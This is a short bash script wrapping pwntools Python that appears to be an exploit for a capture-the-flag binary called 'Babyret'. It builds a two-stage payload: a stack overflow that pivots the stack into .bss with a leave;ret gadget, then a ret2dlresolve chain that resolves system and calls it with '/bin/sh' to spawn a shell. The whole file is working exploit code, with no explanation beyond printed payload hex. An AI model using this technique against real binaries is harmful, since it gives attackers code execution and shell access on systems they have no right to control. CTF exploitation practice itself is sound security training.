#!/bin/bash
cd /home/kali/ctf/Babyret
python3 <<'PYEOF'
from pwn import *
context(arch='i386', os='linux')
elf = ELF('./pwn')
LEAVE_RET = 0x804848b
PLT0 = 0x8048310
SCANF_BSS = 0x804A060
PIVOT = 0x804A900
DL_DATA = 0x804A940
stage1 = b'A'*42 + p32(PIVOT) + p32(LEAVE_RET) + b'B'*14
dl = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'], data_addr=DL_DATA)
binsh = dl.data_addr + dl.payload.index(b'/bin/sh')
chain = p32(0) + p32(PLT0) + p32(dl.reloc_index) + p32(0xdeadbeef) + p32(binsh)
stage2 = b'A'*(PIVOT-SCANF_BSS) + chain + b'A'*(DL_DATA-PIVOT-len(chain)) + dl.payload
print('reloc_index', hex(dl.reloc_index))
print('binsh', hex(binsh))
print('stage2_len', len(stage2))
print('STAGE1_HEX=' + stage1.hex())
print('STAGE2_HEX=' + stage2.hex())
PYEOF
